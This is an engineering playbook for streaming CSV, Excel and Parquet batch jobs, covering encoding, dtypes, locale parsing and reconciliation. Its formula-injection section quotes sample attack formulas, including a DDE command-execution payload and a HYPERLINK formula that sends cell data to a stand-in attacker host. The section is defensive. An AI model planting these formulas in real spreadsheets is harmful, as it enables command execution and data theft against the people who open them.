# Deterministic CSV, Excel & Parquet Batch Playbook

Engineering reference for bounded-memory tabular automation, RFC 4180 compliance, OWASP spreadsheet formula-injection neutralization, exact dtype contracts, and end-to-end reconciliation.

## 1. Streaming Engine Selection & Memory Matrix

| File Format & Size | Recommended Streaming Reader | Recommended Streaming Writer | Typical Peak RSS (1 GB Input) |
| --- | --- | --- | --- |
| **CSV/TSV (`> 50 MB`)** | Python `csv.DictReader` (chunk loop), `pyarrow.csv.open_csv(block_size=1<<20)`, or `polars.scan_csv` | `csv.writer` buffered (`newline=""`) or `pyarrow.parquet.ParquetWriter` | `40–120 MB` |
| **Excel XLSX (`> 20k rows`)** | `openpyxl.load_workbook(..., read_only=True, data_only=True)` or `fastexcel.read_excel` (Rust `calamine`) | `openpyxl.Workbook(write_only=True)` or `xlsxwriter` (`constant_memory: True`) | `60–180 MB` |
| **Parquet (`>= 100 MB`)** | `pyarrow.parquet.ParquetFile.iter_batches(batch_size=65536)` | `pyarrow.parquet.ParquetWriter(..., compression="zstd", compression_level=3)` | `80–200 MB` |

**Never** call default `openpyxl.load_workbook(path)` (DOM mode expands a 50 MB XLSX into `> 1.8 GB` RAM) or `pandas.read_csv(path)` without `chunksize` and `dtype` map on unbounded batch inputs.

## 2. Encoding, BOM & RFC 4180 Normalization Rules

1. **BOM Stripping**: Always decode UTF-8 inputs via `encoding="utf-8-sig"`. If raw bytes start with `0xFF 0xFE` or `0xFE 0xFF`, explicitly decode `utf-16` and re-encode output strictly as UTF-8.
2. **Embedded Newlines & Quotes**: Open Python file streams with `newline=""` so the RFC 4180 parser—not Python universal newlines—controls record boundaries inside quoted multi-line fields.
3. **Header Canonicalization**: Trim leading/trailing whitespace, assert exact expected header set (no missing columns, no duplicate column names), and fail fast with exit code `2` on contract drift rather than shifting columns silently.
4. **Null Sentinel Discipline**: Distinguish empty string `""` vs explicit null tokens (`"NULL"`, `"N/A"`, `"\\N"`). Never silently convert string `"NA"` (North America / Namibia ISO code) into `NULL` (`keep_default_na=False` in pandas, explicit `null_values=[""]` in Polars/PyArrow).

## 3. OWASP Spreadsheet Formula-Injection Neutralization

Spreadsheet engines (Excel, Calc, Sheets) evaluate strings beginning with trigger characters as executable formulas or DDE commands (`=cmd|'/C calc'!A0`, `=HYPERLINK("https://evil.example?d="&A1,"Click")`, `+2+5`, `-2+3`, `@SUM(1+1)`).

| Cell Type | Untrusted Raw Value | Neutralization Rule | Safe Exported Value |
| --- | --- | --- | --- |
| **Untrusted String** | `=HYPERLINK("https://x.test","Invoice")` | Starts with `=`, `+`, `-`, `@`, `\t`, or `\r` (including after leading spaces) -> prepend `'` | `'=HYPERLINK("https://x.test","Invoice")` |
| **Untrusted String** | `   +1-800-555-0199` | Leading whitespace followed by `+` -> prepend `'` | `'   +1-800-555-0199` |
| **Typed Negative Currency** | `Decimal("-45.20")` | Stored as genuine numeric cell in XLSX (`number_format = "0.00"`) or verified numeric column in Parquet | `-45.20` (numeric, never formula string) |
| **Leading-Zero ID** | `"0041928"` | Explicit string schema + XLSX text format (`number_format = "@"`), never cast to integer | `"0041928"` |

## 4. Explicit Dtype & Parquet Layout Standards

- **Identifiers & Codes**: ZIP/postal codes, phone numbers, EAN/UPC barcodes, GL codes, credit-card last-4, and >15-digit IDs -> Arrow `pa.string()` / `pl.Utf8`.
- **Financial Amounts**: Always `Decimal` in Python -> Arrow `pa.decimal128(18, 2)` (or exact currency minor-unit precision, e.g., `(18, 4)` for unit prices).
- **Dates & Timestamps**: Parse using explicit strict format (`datetime.strptime(val, "%Y-%m-%d").date()`); store as Arrow `pa.date32()` or UTC `pa.timestamp("us", tz="UTC")`.
- **Parquet Row-Group Sizing**: Target `100,000` to `500,000` rows (~64–128 MB uncompressed) per row group with `compression="zstd"`, dictionary encoding enabled on low-cardinality strings (`currency`, `country_code`), and min/max column statistics enabled for predicate pushdown.

## 5. Locale, Date & Numeric Parsing Pitfalls

| Input Hazard | Raw Cell Example | Failure Mode Under Defaults | Deterministic Mitigation |
| --- | --- | --- | --- |
| **Ambiguous Slash Dates** | `03/04/2026` | Silently swaps March 4 and April 3 across US/EU locales | Require ISO-8601 (`%Y-%m-%d`) or a contract-pinned explicit `strptime` format; quarantine non-matching strings |
| **Excel Serial Dates** | `46096` (1900 epoch) | Imported as raw integer when reading unformatted cells or wrong 1904 Mac epoch | Inspect workbook `wb.epoch`; convert serial offsets explicitly against `1899-12-30` (1900 system) or `1904-01-01` (1904 system) |
| **European Decimal Commas** | `"1.250,75"` | Parsed as string or fails `Decimal()` conversion | Declare explicit locale in contract (`thousands="."`, `decimal=","`), normalize to `"1250.75"` before `Decimal` parsing |
| **Scientific Notation Leakage** | `"4.11111E+15"` | Upstream Excel already truncated digits 16+ of card/tracking numbers | Reject scientific-notation patterns on identifier columns at ingest (`^\d+$` regex) and alert upstream producer |
| **Empty Tail Rows in XLSX** | 1,048,576 blank styled rows | Streaming loop iterates millions of empty rows and bloats runtime | Detect all-`None` rows via `all(v is None for v in row)` and stop after configurable trailing blank threshold (`>= 100` consecutive blank rows) |

## 6. Reconciliation Manifest Contract (`*.reconcile.json`) & Exit Codes

Every batch job MUST write a deterministic JSON audit artifact containing:
- `schema_version`, `run_utc`, `input_path`, `input_sha256`
- `outputs`: array of `{path, format, sha256, bytes}`
- `counts`: `{rows_read, rows_written, rows_quarantined}` enforcing invariant `rows_read == rows_written + rows_quarantined`
- `control_totals`: per-monetary-column `{input_sum, written_sum, quarantined_sum, delta}` serialized as exact base-10 strings (`"0.00"` delta required)
- `sanitization_stats`: `{formula_cells_neutralized, bom_stripped, crlf_normalized}`

Standard CLI exit codes for batch orchestrator integration:
- `0`: Batch completed, atomic renames committed, reconciliation delta equals `"0.00"`, quarantine ratio within SLA.
- `2`: Fatal input contract violation (missing required header, unsupported encoding, unreadable zip container).
- `3`: Reconciliation or quarantine-budget breach (monetary delta != `"0.00"` or quarantined rows exceed configured threshold).

